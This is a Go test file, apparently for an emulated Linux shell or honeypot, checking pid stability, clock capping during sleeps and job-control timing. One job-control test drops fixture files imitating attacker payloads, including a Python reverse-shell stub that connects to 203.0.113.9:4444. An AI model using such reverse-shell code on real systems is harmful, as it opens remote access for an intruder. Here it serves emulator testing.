package shell

import (
	"math"
	"strconv"
	"strings"
	"testing"
	"time"
)

// TestClkShellPIDFixed: the shell's own pid is taken once, when it starts: a sleep does not move $$,
// in the web's sh -c (Run) and in ssh's bash -c, also when the pid clock moves on meanwhile.
func TestClkShellPIDFixed(t *testing.T) {
	h := rootHost(t)
	h.usePIDs([]PIDUse{{At: time.Now().Add(5 * time.Second).UnixMilli(), N: 40}}) // another connection's pids, during the sleep
	if l := strings.Fields(Run(h.Clone(), "echo $$; sleep 120; echo $$; sleep 120; echo $$", "").Stdout); len(l) != 3 || l[0] != l[1] || l[1] != l[2] {
		t.Errorf("sh -c: %q", l)
	}
	if l := strings.Fields(bshCommand(h.Clone(), "echo $$; sleep 120; echo $$").Stdout); len(l) != 2 || l[0] != l[1] {
		t.Errorf("bash -c: %q", l)
	}
}

// TestClkClockCap: the run's clock moves with its sleeps no further than MaxHold (the core's Dmax),
// the longest a reply waits for them: date and a new file's mtime after sleep 1000 or sleep inf are
// MaxHold on.
func TestClkClockCap(t *testing.T) {
	for _, line := range []string{"sleep 1000; date +%s; touch /tmp/c; stat -c %Y /tmp/c", "sleep inf; date +%s; touch /tmp/c; stat -c %Y /tmp/c"} {
		before := time.Now()
		r := bshCommand(rootHost(t), line)
		after := time.Now()
		f := strings.Fields(r.Stdout)
		if len(f) != 2 || r.Stderr != "" {
			t.Fatalf("%s: %q %q", line, r.Stdout, r.Stderr)
		}
		lo, hi := before.Add(SleepHold(MaxHold)).Unix(), after.Add(SleepHold(MaxHold)).Unix()+1
		for _, v := range f {
			if n, _ := strconv.ParseInt(v, 10, 64); n < lo || n > hi {
				t.Errorf("%s: clock %d, want %d to %d", line, n, lo, hi)
			}
		}
	}
	for _, c := range []struct {
		sleep float64
		want  time.Duration
	}{{0, 0}, {-1, 0}, {math.NaN(), 0}, {2.5, 2500 * time.Millisecond}, {MaxHold + 1, 23 * time.Second}, {math.Inf(1), 23 * time.Second}, {1e300, 23 * time.Second}} {
		if got := SleepHold(c.sleep); got != c.want {
			t.Errorf("SleepHold(%v) = %v, want %v", c.sleep, got, c.want)
		}
	}
}

// TestClkPIDsBetween: the pids between two times, counted without the cron runs since the boot,
// are what the pid clock moves by, cron jobs and tries included.
func TestClkPIDsBetween(t *testing.T) {
	h := rootHost(t)
	if len(h.cronJobs()) == 0 {
		t.Fatal("no cron jobs to count")
	}
	now := time.Now()
	h.Tries = []AuthTry{{At: now.Add(-30 * time.Minute).Unix(), IP: "203.0.113.7", Port: 40000}, {At: now.Add(-29 * time.Minute).Unix(), IP: "203.0.113.7", Port: 40001}}
	for _, from := range []time.Time{now, now.Truncate(time.Minute), now.Truncate(time.Minute).Add(time.Second), now.Add(-time.Hour), now.Add(-time.Hour).In(time.FixedZone("IST", 19800))} {
		for _, d := range []time.Duration{0, time.Second, 59 * time.Second, 61 * time.Second, SleepHold(MaxHold), 3 * time.Hour} {
			if got, want := h.PIDsBetween(from, from.Add(d)), h.pidAt(from.Add(d))-h.pidAt(from); got != want {
				t.Errorf("from %v for %v: %d pids, want %d", from, d, got, want)
			}
		}
	}
}

// TestClkJobsOnClock: jobs, kill and the job table go by the session's clock, as ps does: a job the
// line's sleep outlived is done, and a job started after a sleep starts then.
func TestClkJobsOnClock(t *testing.T) {
	h := testHost(t)
	h.Tools = linuxTools(t)
	drop(h, "/var/lib/postgresql/upd", mkELF(62, "", nil, "\x00https://203.0.113.9:8443/x\x00"))
	drop(h, "/var/lib/postgresql/rev.py", []byte("#!/usr/bin/python3\nimport socket,os\ns=socket.socket()\ns.connect((\"203.0.113.9\",4444))\nos.dup2(s.fileno(),0)\n"))
	l := newLive(t, h)
	l.run("sleep 10 &")
	r := l.run("sleep 20; jobs; kill %1")
	if strings.Contains(r.Stdout, "Running") || !strings.Contains(r.Stderr, "-bash: kill: %1: no such job\n") || !strings.Contains(r.Stderr, "Done                    sleep 10\n") {
		t.Errorf("a job the sleep outlived: %q %q", r.Stdout, r.Stderr)
	}
	if r := bshCommand(rootHost(t), "sleep 10 & sleep 20; kill $!; echo $?"); r.Stdout != "1\n" || !strings.Contains(r.Stderr, " - No such process\n") {
		t.Errorf("kill after the job ended: %q %q", r.Stdout, r.Stderr)
	}
	// Jobs started after the sleep: a program, a python script that connects out, and the shell's own.
	r = l.run("sleep 20; ./upd & a=$!; ./rev.py & b=$!; sleep 30 & c=$!; for p in $a $b $c; do cut -d' ' -f22 /proc/$p/stat; done; cut -d' ' -f1 /proc/uptime; jobs")
	f := strings.Fields(r.Stdout)
	if len(f) < 4 {
		t.Fatalf("%q %q", r.Stdout, r.Stderr)
	}
	up, _ := strconv.ParseFloat(f[3], 64)
	for i, v := range f[:3] {
		if n, _ := strconv.Atoi(v); float64(n)/100 < up-2 || float64(n)/100 > up+1 {
			t.Errorf("job %d starts at %s ticks, uptime %s", i+1, v, f[3])
		}
	}
	if strings.Count(r.Stdout, "Running") != 3 {
		t.Errorf("jobs: %q", r.Stdout)
	}
}
